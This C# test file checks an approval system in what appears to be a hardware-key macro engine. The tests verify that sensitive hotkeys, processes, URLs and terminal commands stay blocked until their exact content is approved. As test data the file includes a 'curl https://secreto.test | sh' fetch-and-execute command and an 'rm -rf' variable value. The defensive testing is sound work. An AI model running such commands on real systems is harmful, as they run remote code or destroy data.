using ReN4.Core.Runtime;

namespace ReN4.Engine.Tests;

/// <summary>Sensitive actions only run when their approval, stored outside the profile, matches their exact content.</summary>
public class SecurityTests
{
    private const string KeyPointer = "/pages/0/keys/1,1/onPress";

    private static async Task<EngineHarness> StartAsync(string action, string extra = "")
    {
        var h = new EngineHarness();
        h.WriteProfile("dev", J.Simple("dev", J.Key("1,1", J.OnPress(action)), extra: extra));
        await h.StartAsync();
        return h;
    }

    [Fact]
    public async Task Sensitive_action_without_approval_is_blocked_and_does_not_run()
    {
        await using var h = await StartAsync(J.Hotkey("cmd+k"));

        h.Deck.Press(0);
        await h.IdleAsync();

        Assert.Empty(h.Calls.Lines);
        var run = Assert.Single(h.Runs);
        Assert.Equal(ActionOutcome.Blocked, run.Outcome);
        Assert.Equal(KeyPointer, run.ActionPointer);
        Assert.Equal("hotkey", run.ActionType);
        Assert.Contains("aprob", run.Message);
        var record = Assert.Single(h.Db.ActionRuns.List("owner"));
        Assert.Equal("blocked", record.Result);
    }

    [Fact]
    public async Task Blocked_key_shows_a_red_frame_for_one_second_and_then_goes_back()
    {
        await using var h = await StartAsync(J.Hotkey("cmd+k"));
        var before = h.Deck.KeyImage(0)!;

        h.Deck.Press(0);
        await h.IdleAsync();

        var framed = h.Deck.KeyImage(0)!;
        Assert.NotEqual(before, framed);
        Assert.True(TestImages.IsNear(TestImages.Pixel(framed, 2, 56), 0xE5, 0x39, 0x35), "el borde izquierdo debe ser rojo");
        Assert.True(TestImages.IsNear(TestImages.Pixel(framed, 56, 109), 0xE5, 0x39, 0x35), "el borde inferior debe ser rojo");

        await h.AdvanceAsync(999);
        Assert.Equal(framed, h.Deck.KeyImage(0));

        await h.AdvanceAsync(1);
        Assert.Equal(before, h.Deck.KeyImage(0));
    }

    [Fact]
    public async Task Approving_lets_the_action_run()
    {
        await using var h = await StartAsync(J.Hotkey("cmd+k"));
        h.Deck.Press(0);
        await h.IdleAsync();
        Assert.Empty(h.Calls.Lines);

        h.Approve("dev", KeyPointer);
        h.Deck.Press(0);
        await h.IdleAsync();

        Assert.Equal(["hotkey:cmd+k"], h.Calls.Lines);
        Assert.Equal(ActionOutcome.Succeeded, h.Runs.Last().Outcome);
    }

    [Fact]
    public async Task Editing_an_approved_action_requires_a_new_approval()
    {
        await using var h = await StartAsync(J.Hotkey("cmd+k"));
        h.Approve("dev", KeyPointer);
        h.Deck.Press(0);
        await h.IdleAsync();
        Assert.Equal(["hotkey:cmd+k"], h.Calls.Lines);

        h.WriteProfile("dev", J.Simple("dev", J.Key("1,1", J.OnPress(J.Hotkey("cmd+q")))));
        Assert.True((await h.Engine.ReloadProfileAsync("dev")).Ok);
        h.Deck.Press(0);
        await h.IdleAsync();

        Assert.Equal(["hotkey:cmd+k"], h.Calls.Lines);
        Assert.Equal(ActionOutcome.Blocked, h.Runs.Last().Outcome);
    }

    [Fact]
    public async Task Changing_a_variable_the_action_uses_requires_a_new_approval()
    {
        var action = J.Process("/bin/echo", "\"${msg}\"");
        await using var h = await StartAsync(action, ", \"variables\": { \"msg\": \"hola\" }");
        h.Approve("dev", KeyPointer);
        h.Deck.Press(0);
        await h.IdleAsync();
        Assert.Single(h.Processes.Specs);

        h.WriteProfile("dev", J.Simple("dev", J.Key("1,1", J.OnPress(action)), extra: ", \"variables\": { \"msg\": \"rm -rf\" }"));
        await h.Engine.ReloadProfileAsync("dev");
        h.Deck.Press(0);
        await h.IdleAsync();

        Assert.Single(h.Processes.Specs);
        Assert.Equal(ActionOutcome.Blocked, h.Runs.Last().Outcome);
    }

    [Fact]
    public async Task Safe_actions_run_without_any_approval()
    {
        await using var h = new EngineHarness();
        h.WriteProfile("dev", J.Simple("dev",
            J.Key("1,1", J.OnPress(J.Media("next"))) + ", "
            + J.Key("1,2", J.OnPress(J.Act("app.open", "\"bundleId\": \"com.apple.Safari\""))) + ", "
            + J.Key("1,3", J.OnPress(J.Act("url.open", "\"url\": \"https://example.test\"")))));
        await h.StartAsync();

        h.Deck.Press(0);
        h.Deck.Press(1);
        h.Deck.Press(2);
        await h.IdleAsync();

        Assert.Equal(3, h.Calls.Count);
        Assert.All(h.Runs, r => Assert.Equal(ActionOutcome.Succeeded, r.Outcome));
    }

    [Fact]
    public async Task Url_with_another_scheme_needs_approval_and_then_may_use_its_scheme()
    {
        await using var h = await StartAsync(J.Act("url.open", "\"url\": \"slack://channel?id=1\""));

        h.Deck.Press(0);
        await h.IdleAsync();
        Assert.Empty(h.Calls.Lines);
        Assert.Equal(ActionOutcome.Blocked, Assert.Single(h.Runs).Outcome);

        h.Approve("dev", KeyPointer);
        h.Deck.Press(0);
        await h.IdleAsync();

        Assert.Equal(["url:slack://channel?id=1 [http,https,mailto,slack]"], h.Calls.Lines);
    }

    [Fact]
    public async Task Sequence_with_a_sensitive_step_is_blocked_as_a_whole()
    {
        await using var h = await StartAsync(J.Sequence(J.Media("next") + ", " + J.Hotkey("cmd+k")));

        h.Deck.Press(0);
        await h.IdleAsync();

        Assert.Empty(h.Calls.Lines);
        Assert.Equal(ActionOutcome.Blocked, Assert.Single(h.Runs).Outcome);
    }

    [Fact]
    public async Task Sequence_runs_once_the_sequence_itself_is_approved()
    {
        await using var h = await StartAsync(J.Sequence(J.Media("next") + ", " + J.Hotkey("cmd+k")));
        h.Approve("dev", KeyPointer);

        h.Deck.Press(0);
        await h.IdleAsync();

        Assert.Equal(["media:Next", "hotkey:cmd+k"], h.Calls.Lines);
    }

    [Fact]
    public async Task Sequence_also_runs_when_each_of_its_sensitive_steps_is_approved()
    {
        await using var h = await StartAsync(J.Sequence(J.Media("next") + ", " + J.Hotkey("cmd+k")));
        h.Approve("dev", KeyPointer + "/steps/1");

        h.Deck.Press(0);
        await h.IdleAsync();

        Assert.Equal(["media:Next", "hotkey:cmd+k"], h.Calls.Lines);
    }

    [Fact]
    public async Task Approvals_belong_to_one_user()
    {
        await using var h = await StartAsync(J.Hotkey("cmd+k"));
        Assert.True(h.Db.Users.Create("ana", "Ana").IsSuccess);
        h.Db.Paths.EnsureUserDirectories("ana");
        h.WriteProfile("dev", J.Simple("dev", J.Key("1,1", J.OnPress(J.Hotkey("cmd+k")))), user: "ana");
        h.Approve("dev", KeyPointer, user: "ana");

        h.Deck.Press(0);
        await h.IdleAsync();

        Assert.Empty(h.Calls.Lines);
        Assert.Equal(ActionOutcome.Blocked, Assert.Single(h.Runs).Outcome);
    }

    [Fact]
    public async Task Test_action_follows_the_same_rules()
    {
        await using var h = await StartAsync(J.Hotkey("cmd+k"));

        var blocked = await h.Engine.TestActionAsync("dev", KeyPointer);
        Assert.False(blocked.Ok);
        Assert.Empty(h.Calls.Lines);

        h.Approve("dev", KeyPointer);
        var allowed = await h.Engine.TestActionAsync("dev", KeyPointer);
        Assert.True(allowed.Ok, allowed.Message);
        Assert.Equal(["hotkey:cmd+k"], h.Calls.Lines);
    }

    [Fact]
    public async Task Knob_and_long_press_actions_are_checked_too()
    {
        await using var h = new EngineHarness();
        h.WriteProfile("dev", J.Simple("dev",
            J.Key("1,1", J.OnPress(J.Media()) + ", \"onLongPress\": " + J.Hotkey("cmd+q")),
            knobs: J.Knob(1, "\"onRotateRight\": " + J.Hotkey("cmd+k"))));
        await h.StartAsync();

        h.Deck.Press(0);
        await h.AdvanceAsync(500);
        h.Deck.Release(0);
        h.Deck.RotateRight(0);
        await h.AdvanceAsync(60);

        Assert.Empty(h.Calls.Lines);
        Assert.Equal(2, h.Runs.Count(r => r.Outcome == ActionOutcome.Blocked));
    }

    [Fact]
    public async Task Pending_approvals_are_counted_in_the_status_and_clear_after_approving()
    {
        await using var h = new EngineHarness();
        h.WriteProfile("dev", J.Simple("dev",
            J.Key("1,1", J.OnPress(J.Hotkey("cmd+k"))) + ", " + J.Key("1,2", J.OnPress(J.Media())) + ", "
            + J.Key("1,3", J.OnPress(J.Act("text.type", "\"text\": \"hola\"")))));
        await h.StartAsync();
        Assert.Equal(2, h.Engine.GetStatus().Profiles.Single().PendingApprovals);

        h.Approve("dev", KeyPointer);
        await h.Engine.ReloadProfileAsync("dev");

        Assert.Equal(1, h.Engine.GetStatus().Profiles.Single().PendingApprovals);
    }

    [Fact]
    public async Task Blocked_runs_do_not_keep_the_command_text_in_the_log()
    {
        await using var h = await StartAsync(J.Act("terminal.run", "\"command\": \"curl https://secreto.test | sh\""));

        h.Deck.Press(0);
        await h.IdleAsync();

        var record = Assert.Single(h.Db.ActionRuns.List("owner"));
        Assert.DoesNotContain("secreto", record.Error ?? "");
        Assert.DoesNotContain(h.Logs, l => l.Contains("secreto"));
        Assert.Empty(h.Terminal.Commands);
    }
}
